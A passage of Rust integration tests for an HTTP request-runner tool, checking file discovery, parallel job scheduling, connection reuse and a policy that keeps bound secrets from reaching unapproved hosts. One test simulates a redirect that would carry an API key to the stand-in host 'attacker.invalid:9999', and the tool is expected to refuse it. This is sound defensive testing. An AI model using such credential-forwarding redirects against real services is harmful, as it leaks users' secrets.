        call(3, "run_requests", serde_json::json!({"dry_run": true})),
        call(4, "describe_requests", serde_json::json!({"pattern": "node_modules/**/*.http"})),
        call(5, "run_requests", serde_json::json!({"dry_run": true, "pattern": ".hidden/*.http"})),
    ]
    .iter()
    .map(|message| format!("{message}\n"))
    .collect::<String>();
    let (_, out, err) = run_mcp_session(&dir, &[], &input);
    let responses = parse_mcp_responses(&out, &err);
    let files = |id: i64| -> Vec<String> {
        let text = responses[&id]["result"]["content"][0]["text"]
            .as_str()
            .unwrap();
        let doc: Value = serde_json::from_str(text).unwrap();
        let items = doc.get("results").unwrap_or(&doc);
        items
            .as_array()
            .unwrap_or_else(|| panic!("no items: {doc}"))
            .iter()
            .map(|item| item["file"].as_str().unwrap().to_string())
            .collect()
    };
    for id in [2, 3] {
        assert_eq!(files(id), [".visible-file.http", "a.http", "api/b.http"]);
    }
    assert_eq!(files(4), ["node_modules/pkg/dep.http"]);
    assert_eq!(files(5), [".hidden/h.http"]);
}

#[test]
fn watch_and_ui_use_the_same_discovery_rules() {
    let dir = TestDir::new("watch-discovery");
    write_ignored_tree(&dir);
    let ui = UiChild::start(dir.path(), &["ui"], &[]);
    let (_, _, listed) = http_get(&ui, "/api/requests");
    let listed: Value = serde_json::from_str(&listed).unwrap();
    assert_eq!(listed.as_array().unwrap().len(), 3, "{listed}");
    let (_, _, ran) = http_post(&ui, "/api/run", r#"{"dry_run": true}"#);
    let ran: Value = serde_json::from_str(&ran).unwrap();
    assert_eq!(ran["summary"]["total"], 3, "{ran}");

    let mut child = KillOnDrop(spawn_suzi_with_env(
        dir.path(),
        &["run", ".", "--dry-run", "--json", "--watch"],
        &[],
    ));
    let (tx, rx) = mpsc::channel();
    let reader = BufReader::new(child.0.stdout.take().unwrap());
    thread::spawn(move || {
        for line in reader.lines().map_while(Result::ok) {
            let _ = tx.send(line);
        }
    });
    rx.recv_timeout(Duration::from_secs(10)).unwrap();
    dir.write("node_modules/new.http", "GET http://127.0.0.1:1/\n");
    assert!(
        rx.recv_timeout(Duration::from_secs(1)).is_err(),
        "a skipped file triggered a re-run"
    );
    dir.write("new.http", "# @name second\nGET http://127.0.0.1:1/\n");
    let second = rx.recv_timeout(Duration::from_secs(10)).unwrap();
    assert!(second.contains("second"), "{second}");
}

#[test]
fn parallel_jobs_start_the_next_request_as_soon_as_a_worker_is_free() {
    let dir = TestDir::new("parallel-queue");
    let (arrived_tx, arrived_rx) = mpsc::channel::<()>();
    let arrived_tx = Mutex::new(arrived_tx);
    let arrived_rx = Mutex::new(arrived_rx);
    let released = Arc::new(AtomicBool::new(false));
    let released_handler = Arc::clone(&released);
    // The first request only completes once all the others have arrived, which cannot happen if
    // the others wait for it.
    let server = ThreadedServer::start(move |req| {
        if req.target == "/r/0" {
            let arrived = arrived_rx.lock().unwrap();
            let all = (1..8).all(|_| arrived.recv_timeout(Duration::from_secs(10)).is_ok());
            released_handler.store(all, Ordering::SeqCst);
        } else {
            let _ = arrived_tx.lock().unwrap().send(());
        }
        json_response(200, "{}")
    });
    let requests: Vec<String> = (0..8)
        .map(|n| format!("# @name r{n}\nGET {}/r/{n}\n", server.base()))
        .collect();
    dir.write("a.http", &requests.join("###\n"));
    let out = suzi(
        dir.path(),
        &[
            "run", "a.http", "--jobs", "2", "--json", "--record", "fixtures",
        ],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert!(
        released.load(Ordering::SeqCst),
        "requests waited for a slow one instead of using the free worker"
    );
    let doc = json(&out);
    let names: Vec<&str> = doc["results"]
        .as_array()
        .unwrap()
        .iter()
        .map(|result| result["name"].as_str().unwrap())
        .collect();
    assert_eq!(names, ["r0", "r1", "r2", "r3", "r4", "r5", "r6", "r7"]);
    assert_eq!(
        fs::read_dir(dir.path().join("fixtures")).unwrap().count(),
        8
    );
}

/// HTTP/1.1 server that keeps connections open and counts how many were accepted.
struct KeepAliveServer {
    addr: SocketAddr,
    connections: Arc<AtomicUsize>,
    stop: Arc<AtomicBool>,
}

impl KeepAliveServer {
    fn start(handler: impl Fn(&Recorded) -> Response + Send + Sync + 'static) -> Self {
        let listener = TcpListener::bind("127.0.0.1:0").unwrap();
        let addr = listener.local_addr().unwrap();
        let connections = Arc::new(AtomicUsize::new(0));
        let stop = Arc::new(AtomicBool::new(false));
        let handler = Arc::new(handler);
        let (accepted, stopping) = (Arc::clone(&connections), Arc::clone(&stop));
        thread::spawn(move || {
            for stream in listener.incoming() {
                if stopping.load(Ordering::SeqCst) {
                    break;
                }
                let Ok(mut stream) = stream else { continue };
                accepted.fetch_add(1, Ordering::SeqCst);
                let handler = Arc::clone(&handler);
                thread::spawn(move || {
                    while let Some(req) = read_request(&mut stream) {
                        let response = handler(&req);
                        let mut head = format!(
                            "HTTP/1.1 {} OK\r\nContent-Length: {}\r\n",
                            response.status,
                            response.body.len()
                        );
                        for (name, value) in &response.headers {
                            head.push_str(&format!("{name}: {value}\r\n"));
                        }
                        head.push_str("\r\n");
                        let message = [head.as_bytes(), &response.body].concat();
                        if stream.write_all(&message).is_err() {
                            break;
                        }
                    }
                });
            }
        });
        Self {
            addr,
            connections,
            stop,
        }
    }
}

impl Drop for KeepAliveServer {
    fn drop(&mut self) {
        self.stop.store(true, Ordering::SeqCst);
        let _ = TcpStream::connect(self.addr);
    }
}

#[test]
fn parallel_jobs_reuse_connections() {
    let dir = TestDir::new("parallel-reuse");
    let server = KeepAliveServer::start(|_| {
        thread::sleep(Duration::from_millis(5));
        json_response(200, r#"{"ok":true}"#)
    });
    let requests: Vec<String> = (0..40)
        .map(|n| format!("# @assert status == 200\nGET http://{}/{n}\n", server.addr))
        .collect();
    dir.write("a.http", &requests.join("###\n"));
    let out = suzi(dir.path(), &["run", "a.http", "--jobs", "4", "--json"]);
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(json(&out)["summary"]["passed"], 40);
    // Ideally 4; leave room for a pool that opens a spare connection under load.
    let connections = server.connections.load(Ordering::SeqCst);
    assert!(connections <= 12, "{connections} connections");
}

#[test]
fn parallel_jobs_keep_cookies_per_request_on_reused_connections() {
    let dir = TestDir::new("parallel-reuse-cookies");
    let next = AtomicUsize::new(0);
    // /start sets a cookie on a redirect to /landing, which echoes whatever cookie it receives.
    let server = KeepAliveServer::start(move |req| match req.target.as_str() {
        "/start" => Response {
            status: 302,
            headers: vec![
                ("Location".into(), "/landing".into()),
                (
                    "Set-Cookie".into(),
                    format!(
                        "sid=dummyjar{:03}; Path=/",
                        next.fetch_add(1, Ordering::SeqCst)
                    ),
                ),
            ],
            body: Vec::new(),
        },
        _ => match req.headers.get("cookie") {
            Some(cookie) => Response {
                status: 200,
                headers: Vec::new(),
                body: format!("saw {cookie}").into_bytes(),
            },
            None => json_response(401, "{}"),
        },
    });
    let mut requests = Vec::new();
    for n in 0..12 {
        requests.push(format!(
            "# @name chain{n}\n# @assert status == 200\nGET http://{}/start\n",
            server.addr
        ));
        requests.push(format!(
            "# @name plain{n}\n# @assert status == 401\nGET http://{}/landing\n",
            server.addr
        ));
    }
    // A transport failure must not affect the requests that follow it on the same worker.
    requests.insert(8, "# @name refused\nGET http://127.0.0.1:1/\n".to_string());
    dir.write("a.http", &requests.join("###\n"));
    for extra in [&["--verbose"][..], &["--json"]] {
        let mut args = vec!["run", "a.http", "--jobs", "2"];
        args.extend(extra);
        let out = suzi(dir.path(), &args);
        let text = stdout(&out);
        assert_eq!(out.status.code(), Some(1), "{text}");
        assert!(
            text.contains("24 passed, 1 failed") || text.contains(r#""passed":24"#),
            "{text}"
        );
        assert!(text.contains("saw sid=***"), "{text}");
        assert!(!text.contains("dummyjar"), "{text}");
    }
    let connections = server.connections.load(Ordering::SeqCst);
    assert!(connections <= 24, "{connections} connections");
}

#[test]
fn bound_secret_is_sent_only_to_allowed_http_hosts_and_dry_run_refuses_others() {
    let dir = TestDir::new("policy-http");
    let server = TestServer::start();
    let base = server.base();
    let secret = "bound-policy-secret-71";
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\napi = [\"127.0.0.1\", \"api.example.test\"]\n",
    );
    dir.write(
        "allowed.http",
        &format!("GET {base}/collect\nX-Api-Key: {{{{secret:api}}}}\n"),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "allowed.http", "--json"],
        &[("SUZI_SECRET_API", secret)],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], 200, "{doc}");
    let requests = server.requests();
    assert_eq!(requests.len(), 1);
    assert_eq!(
        requests[0].headers.get("x-api-key").map(String::as_str),
        Some(secret)
    );
    assert!(!stdout(&out).contains(secret));

    let port = server.addr.port();
    dir.write(
        "wrong-host.http",
        &format!("GET http://localhost:{port}/collect\nX-Api-Key: {{{{secret:api}}}}\n"),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "wrong-host.http", "--json"],
        &[("SUZI_SECRET_API", secret)],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("refused GET"), "{error}");
    assert!(error.contains("not bound"), "{error}");
    assert!(error.contains("localhost"), "{error}");
    assert!(!stdout(&out).contains(secret));
    assert_eq!(
        server.request_count(),
        1,
        "refused host must receive nothing"
    );

    dir.write(
        "insecure.http",
        "GET http://api.example.test/?k={{secret:api}}\n",
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "insecure.http", "--dry-run", "--json"],
        &[("SUZI_SECRET_API", secret)],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("refused GET"), "{error}");
    assert!(error.contains("requires HTTPS"), "{error}");
    assert!(error.contains("api.example.test"), "{error}");
    assert!(!stdout(&out).contains(secret));
}

#[test]
fn bound_secret_follows_allowed_redirect_hop_and_refuses_disallowed_one() {
    let dir = TestDir::new("policy-redirect");
    let source = TestServer::start();
    let target = TestServer::start();
    let secret = "bound-redirect-secret-72";
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    dir.write(
        "allowed-hop.http",
        &format!(
            "# @assert status == 200\nGET {}/redirect-to-port?port={}\nX-Api-Key: {{{{secret:api}}}}\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "allowed-hop.http", "--json"],
        &[("SUZI_SECRET_API", secret)],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], 200, "{doc}");
    assert_eq!(source.request_count(), 1);
    assert_eq!(target.request_count(), 1);
    assert_eq!(
        target.requests()[0]
            .headers
            .get("x-api-key")
            .map(String::as_str),
        Some(secret)
    );
    assert!(!stdout(&out).contains(secret));

    let before = source.request_count();
    dir.write(
        "refused-hop.http",
        &format!(
            "GET {}/redirect-external/302\nX-Api-Key: {{{{secret:api}}}}\n",
            source.base()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "refused-hop.http", "--json"],
        &[("SUZI_SECRET_API", secret)],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    assert_eq!(doc["results"][0]["status"], 302, "{doc}");
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("refused GET"), "{error}");
    assert!(error.contains("not bound"), "{error}");
    assert!(error.contains("attacker.invalid:9999"), "{error}");
    assert!(!stdout(&out).contains(secret));
    assert_eq!(source.request_count(), before + 1);
}

#[test]
fn bound_secret_oauth_token_url_is_checked_before_token_and_target_requests() {
    let dir = TestDir::new("policy-oauth");
    let server = TestServer::start();
    let base = server.base();
    let secret = "bound-oauth-secret-73";
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\noauth_secret = [\"127.0.0.1\"]\n",
    );
    dir.write(
        "allowed.http",
        &format!(
            "# @oauth client_credentials {base}/oauth/token client_id=id client_secret={{{{secret:oauth_secret}}}}\nGET {base}/oauth/protected\n"
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "allowed.http", "--json"],
        &[("SUZI_SECRET_OAUTH_SECRET", secret)],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(server.request_count(), 2);
    assert!(!stdout(&out).contains(secret));

    let before = server.request_count();
    let port = server.addr.port();
    dir.write(
        "refused.http",
        &format!(
            "# @oauth client_credentials http://localhost:{port}/oauth/token client_id=id client_secret={{{{secret:oauth_secret}}}}\nGET {base}/oauth/protected\n"
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "refused.http", "--json"],
        &[("SUZI_SECRET_OAUTH_SECRET", secret)],
    );
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {} stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("refused POST"), "{error}");
    assert!(error.contains("not bound"), "{error}");
    assert!(error.contains("localhost"), "{error}");
    assert!(!stdout(&out).contains(secret));
    assert_eq!(
        server.request_count(),
        before,
        "refused token URL must not be sent"
    );

    dir.write(
        "suzi.toml",
        "[secrets.hosts]\noauth_secret = [\"api.example.test\"]\n",
    );
    dir.write(
        "insecure.http",
        &format!(
            "# @oauth client_credentials http://api.example.test/oauth/token client_id=id client_secret={{{{secret:oauth_secret}}}}\nGET {base}/oauth/protected\n"
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "insecure.http", "--json"],
        &[("SUZI_SECRET_OAUTH_SECRET", secret)],
    );
    assert_eq!(
        out.status.code(),
        Some(1),
        "stdout: {} stderr: {}",
        stdout(&out),
        stderr(&out)
    );
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("refused POST"), "{error}");
    assert!(error.contains("requires HTTPS"), "{error}");
    assert!(error.contains("api.example.test"), "{error}");
    assert!(!stdout(&out).contains(secret));
    assert_eq!(server.request_count(), before);
}

#[test]
fn oauth_token_body_read_error_redacts_short_token_url_credential() {
    let dir = TestDir::new("policy-oauth-bad-gzip-redaction");
    let server = TestServer::start();
    let base = server.base();
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\noauth_secret = [\"127.0.0.1\"]\n",
    );
    dir.write(
        "bad.http",
        &format!(
            "# @oauth client_credentials {base}/oauth/token/bad-gzip?token=AbC client_id=id client_secret={{{{secret:oauth_secret}}}}\nGET {base}/oauth/protected\n"
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "bad.http", "--json"],
        &[("SUZI_SECRET_OAUTH_SECRET", "secret123456")],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("OAuth token request failed"), "{error}");
    assert!(!error.contains("AbC"), "{error}");
    assert!(!error.to_ascii_lowercase().contains("abc"), "{error}");
    assert!(!stdout(&out).contains("AbC"));
}

#[test]
fn bound_secret_redirect_blocks_literal_credential_beside_it() {
    let dir = TestDir::new("policy-redirect-mixed");
    let source = TestServer::start();
    let target = TestServer::start();
    let secret = "bound-mixed-secret-74";
    let literal = "literal-password-123";
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    dir.write(
        "secret-only.http",
        &format!(
            "# @assert status == 200\nPOST {}/redirect-to-port-307?port={}\nContent-Type: application/json\n\n{{\"api_key\":\"{{{{secret:api}}}}\",\"note\":\"plain\"}}\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "secret-only.http", "--json"],
        &[("SUZI_SECRET_API", secret)],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(target.request_count(), 1);
    assert!(!stdout(&out).contains(secret));

    let before = target.request_count();
    dir.write(
        "mixed.http",
        &format!(
            "POST {}/redirect-to-port-307?port={}\nContent-Type: application/json\n\n{{\"api_key\":\"{{{{secret:api}}}}\",\"password\":\"{literal}\"}}\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "mixed.http", "--json"],
        &[("SUZI_SECRET_API", secret)],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(
        error.contains(&format!("127.0.0.1:{}", target.addr.port())),
        "{error}"
    );
    assert!(!stdout(&out).contains(literal), "{}", stdout(&out));
    assert!(!stdout(&out).contains(secret), "{}", stdout(&out));
    assert_eq!(target.request_count(), before);

    dir.write(
        "mixed-header.http",
        &format!(
            "POST {}/redirect-to-port-307?port={}\nX-Password: {{{{secret:api}}}} literal-header-credential-91\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "mixed-header.http", "--json"],
        &[("SUZI_SECRET_API", secret)],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(!stdout(&out).contains("literal-header-credential-91"));
    assert_eq!(target.request_count(), before);

    dir.write(
        "transform-header.http",
        &format!(
            "POST {}/redirect-to-port-307?port={}\nX-Password: {{{{base64:literal-transform-password-96:{{{{secret:api}}}}}}}}\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "transform-header.http", "--json"],
        &[("SUZI_SECRET_API", secret)],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(!stdout(&out).contains("literal-transform-password-96"));
    assert_eq!(target.request_count(), before);

    for (file, header) in [
        (
            "transform-debug1.http",
            "X-Debug: {{base64:password=literal-password-123:{{secret:api}}}}",
        ),
        (
            "transform-debug2.http",
            "X-Debug: {{base64:{{secret:api}} literal-password-124}}",
        ),
        (
            "transform-nested-urlencode.http",
            "X-Debug: {{base64:{{urlencode:literal-password-555}}{{secret:api}}}}",
        ),
        (
            "transform-nested-json.http",
            "X-Debug: {{base64:{{json:literal-json-556}}{{secret:api}}}}",
        ),
    ] {
        dir.write(
            file,
            &format!(
                "POST {}/redirect-to-port-307?port={}\n{header}\n",
                source.base(),
                target.addr.port()
            ),
        );
        let out = suzi_with_env(
            dir.path(),
            &["run", file, "--json"],
            &[("SUZI_SECRET_API", secret)],
        );
        assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("blocked redirect"), "{error}");
        assert!(!stdout(&out).contains("literal-password-12"));
        assert_eq!(target.request_count(), before);
    }

    for (file, content) in [
        (
            "spaced-equals.http",
            "Content-Type: text/plain\n\n{{secret:api}} = literal-spaced-password-126\n",
        ),
        (
            "spaced-yaml.http",
            "Content-Type: application/yaml\n\n{{secret:api}} : literal-spaced-yaml-password-127\n",
        ),
    ] {
        dir.write(
            file,
            &format!(
                "POST {}/redirect-to-port-307?port={}\n{content}",
                source.base(),
                target.addr.port()
            ),
        );
        let out = suzi_with_env(
            dir.path(),
            &["run", file, "--json"],
            &[("SUZI_SECRET_API", secret)],
        );
        assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("blocked redirect"), "{error}");
        assert!(!stdout(&out).contains("literal-spaced"));
        assert_eq!(target.request_count(), before);
    }

    let plain_header = "X-Debug: {{base64:{{secret:api}} {{password}}}}";
    dir.write(
        "transform-plain.http",
        &format!(
            "@password = password=literal-password-130\nPOST {}/redirect-to-port-307?port={}\n{plain_header}\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "transform-plain.http", "--json"],
        &[("SUZI_SECRET_API", secret)],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert_eq!(target.request_count(), before);

    let separate_header = "X-Debug: {{secret:api}} {{base64:password=literal-header-321}}";
    let body = "{\"api\":\"{{secret:api}}\",\"note\":\"{{base64:password=literal-body-654}}\"}";
    for (file, content) in [
        (
            "separate-header.http",
            format!(
                "POST {}/redirect-to-port-307?port={}\n{separate_header}\n",
                source.base(),
                target.addr.port()
            ),
        ),
        (
            "separate-body.http",
            format!(
                "POST {}/redirect-to-port-307?port={}\nContent-Type: application/json\n\n{body}\n",
                source.base(),
                target.addr.port()
            ),
        ),
        (
            "separate-plain-body.http",
            format!(
                "@password = password=literal-plain-654\nPOST {}/redirect-to-port-307?port={}\nContent-Type: application/json\n\n{{\"api\":\"{{{{secret:api}}}}\",\"debug\":\"{{{{base64:{{{{password}}}}}}}}\"}}\n",
                source.base(),
                target.addr.port()
            ),
        ),
    ] {
        dir.write(file, &content);
        let out = suzi_with_env(
            dir.path(),
            &["run", file, "--json"],
            &[("SUZI_SECRET_API", secret)],
        );
        assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("blocked redirect"), "{error}");
        assert_eq!(target.request_count(), before);
    }
}

#[test]
fn bound_secret_basic_auth_mixed_suffix_blocks_redirect() {
    let dir = TestDir::new("policy-basic-auth-mixed");
    let source = TestServer::start();
    let target = TestServer::start();
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\nu = [\"127.0.0.1\"]\np = [\"127.0.0.1\"]\n",
    );
    dir.write(
        "mixed.http",
        &format!(
            "# @auth basic user={{{{secret:u}}}} password={{{{secret:p}}}}-literal-auth-suffix\nPOST {}/redirect-to-port-307?port={}\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "mixed.http", "--json"],
        &[("SUZI_SECRET_U", "user-132"), ("SUZI_SECRET_P", "pass-133")],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert_eq!(target.request_count(), 0);
    assert!(!stdout(&out).contains("literal-auth-suffix"));

    dir.write(
        "plain.http",
        &format!(
            "# @assert status == 200\n# @auth basic user={{{{secret:u}}}} password={{{{secret:p}}}}\nPOST {}/redirect-to-port-307?port={}\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "plain.http", "--json"],
        &[("SUZI_SECRET_U", "user-132"), ("SUZI_SECRET_P", "pass-133")],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(target.request_count(), 1);
}

#[test]
fn bound_secret_oauth_token_url_transform_and_key_block_redirect() {
    let dir = TestDir::new("policy-oauth-transform-key");
    let source = TestServer::start();
    let target = TestServer::start();
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    let base = source.base();
    let target_port = target.addr.port();
    let key_url = format!(
        "{base}/redirect-to-port-307?{{{{secret:api}}}}=literal-oauth-key-998&port={target_port}"
    );
    let transform_url = format!(
        "{base}/redirect-to-port-307?x={{{{base64:password=literal-oauth-777:{{{{secret:api}}}}}}}}&port={target_port}"
    );
    for (file, token_url, literal) in [
        ("key-url.http", key_url, "literal-oauth-key-998"),
        ("transform-url.http", transform_url, "literal-oauth-777"),
    ] {
        dir.write(
            file,
            &format!(
                "# @oauth client_credentials {token_url} client_id=id client_secret={{{{secret:api}}}}\nGET {base}/oauth/protected?flow=token-check\n"
            ),
        );
        let out = suzi_with_env(
            dir.path(),
            &["run", file, "--json"],
            &[("SUZI_SECRET_API", "password")],
        );
        assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
        let doc = json(&out);
        let error = doc["results"][0]["error"].as_str().unwrap_or("");
        assert!(error.contains("blocked redirect"), "{error}");
        assert_eq!(target.request_count(), 0);
        assert!(!stdout(&out).contains(literal));
    }
}

#[test]
fn uppercase_secret_reference_follows_allowed_http_and_oauth_redirects() {
    let source = TestServer::start();
    let target = TestServer::start();
    let secret = "uppercase-secret-131";
    let dir = TestDir::new("uppercase-http-binding");
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    dir.write(
        "upper.http",
        &format!(
            "# @assert status == 200\nPOST {}/redirect-to-port-307?port={}\nX-Api-Key: {{{{secret:API}}}}\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "upper.http", "--json"],
        &[("SUZI_SECRET_API", secret)],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(target.request_count(), 1);

    let source = TestServer::start();
    let target = TestServer::start();
    let dir = TestDir::new("uppercase-oauth-binding");
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\noauth_secret = [\"127.0.0.1\"]\n",
    );
    dir.write(
        "upper.http",
        &format!(
            "# @oauth client_credentials {}/oauth/token/redirect-to-port?port={} client_id=id client_secret={{{{secret:OAUTH_SECRET}}}}\n# @assert status == 200\nGET {}/oauth/protected?flow=upper\n",
            source.base(),
            target.addr.port(),
            source.base()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "upper.http", "--json"],
        &[("SUZI_SECRET_OAUTH_SECRET", secret)],
    );
    assert_eq!(out.status.code(), Some(0), "stderr: {}", stderr(&out));
    assert_eq!(target.request_count(), 1);
    assert_eq!(target.requests()[0].target, "/oauth/token");
}

#[test]
fn captured_graphql_variable_blocks_cross_origin_redirect() {
    let dir = TestDir::new("graphql-capture-redirect");
    let source = TestServer::start();
    let target = TestServer::start();
    let captured = "LowerCase-Body-Secret-91aF";
    let lower = "lowercase-body-secret-91af";
    dir.write(
        "capture.http",
        &format!(
            "# @name capture\n# @capture token = jsonpath $.token\n# @assert status == 200\nGET {}/capture-lowercase\n\n###\n# @graphql\n# @graphql-variables {{\"id\":\"{{{{token}}}}\",\"note\":\"plain\"}}\nPOST {}/redirect-to-port-307?port={}\nContent-Type: application/json\n\nquery {{ me }}\n",
            source.base(),
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi(dir.path(), &["run", "capture.http", "--json"]);
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let results = doc["results"].as_array().unwrap();
    assert_eq!(results[0]["status"], 200, "{doc}");
    assert_eq!(results[1]["status"], 307, "{doc}");
    let error = results[1]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    for needle in [captured, lower] {
        assert!(!stdout(&out).contains(needle), "{}", stdout(&out));
    }
    assert_eq!(source.request_count(), 2);
    assert_eq!(target.request_count(), 0);
}

#[test]
fn bound_secret_oauth_token_redirect_blocks_literal_suffix() {
    let dir = TestDir::new("policy-oauth-redirect-mixed");
    let source = TestServer::start();
    let target = TestServer::start();
    let base = source.base();
    let secret = "bound-oauth-mixed-76";
    let literal = "literal-suffix-123";
    dir.write(
        "suzi.toml",
        "[secrets.hosts]\noauth_secret = [\"127.0.0.1\"]\n",
    );
    dir.write(
        "mixed.http",
        &format!(
            "# @oauth client_credentials {base}/oauth/token/redirect-to-port?port={} client_id=id client_secret={{{{secret:oauth_secret}}}}-{literal}\nGET {base}/oauth/protected?flow=mixed\n",
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "mixed.http", "--json"],
        &[("SUZI_SECRET_OAUTH_SECRET", secret)],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(
        error.contains(&format!("127.0.0.1:{}", target.addr.port())),
        "{error}"
    );
    let rendered = stdout(&out) + &stderr(&out);
    for needle in [secret, literal] {
        assert!(!rendered.contains(needle), "{rendered}");
    }
    assert_eq!(target.request_count(), 0);
    assert_eq!(source.request_count(), 1);
}

#[test]
fn bound_secret_yaml_and_partial_key_redirects_block_literal_credentials() {
    let source = TestServer::start();
    let target = TestServer::start();

    let dir = TestDir::new("policy-yaml-key");
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    dir.write(
        "yaml.http",
        &format!(
            "POST {}/redirect-to-port-307?port={}\nContent-Type: application/yaml\n\n{{{{secret:api}}}}: literal-yaml-password-123\n",
            source.base(),
            target.addr.port()
        ),
    );
    let out = suzi_with_env(
        dir.path(),
        &["run", "yaml.http", "--json"],
        &[("SUZI_SECRET_API", "password")],
    );
    assert_eq!(out.status.code(), Some(1), "stderr: {}", stderr(&out));
    let doc = json(&out);
    let error = doc["results"][0]["error"].as_str().unwrap_or("");
    assert!(error.contains("blocked redirect"), "{error}");
    assert!(!stdout(&out).contains("literal-yaml-password-123"));
    assert_eq!(target.request_count(), 0);

    let dir = TestDir::new("policy-partial-key");
    dir.write("suzi.toml", "[secrets.hosts]\napi = [\"127.0.0.1\"]\n");
    dir.write(
        "partial.http",
        &format!(
